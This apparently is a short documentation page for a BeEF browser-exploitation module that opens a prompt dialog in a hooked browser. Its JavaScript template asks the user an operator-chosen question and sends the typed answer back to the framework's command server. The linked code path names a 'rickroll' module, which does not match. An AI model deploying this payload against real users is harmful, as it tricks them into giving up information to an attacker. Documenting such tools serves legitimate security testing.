## Summary

* **Objective**: Create a prompt dialog
* **Authors**: wade, bm
* **Browsers**: All

* [Code](https://github.com/beefproject/beef/tree/master/modules/browser/hooked_origin/rickroll)

## Internal Working


```js

var answer = prompt("<%== @question %>","")
beef.net.send('<%= @command_url %>', <%= @command_id %>, 'answer='+answer);

```

## Feedback

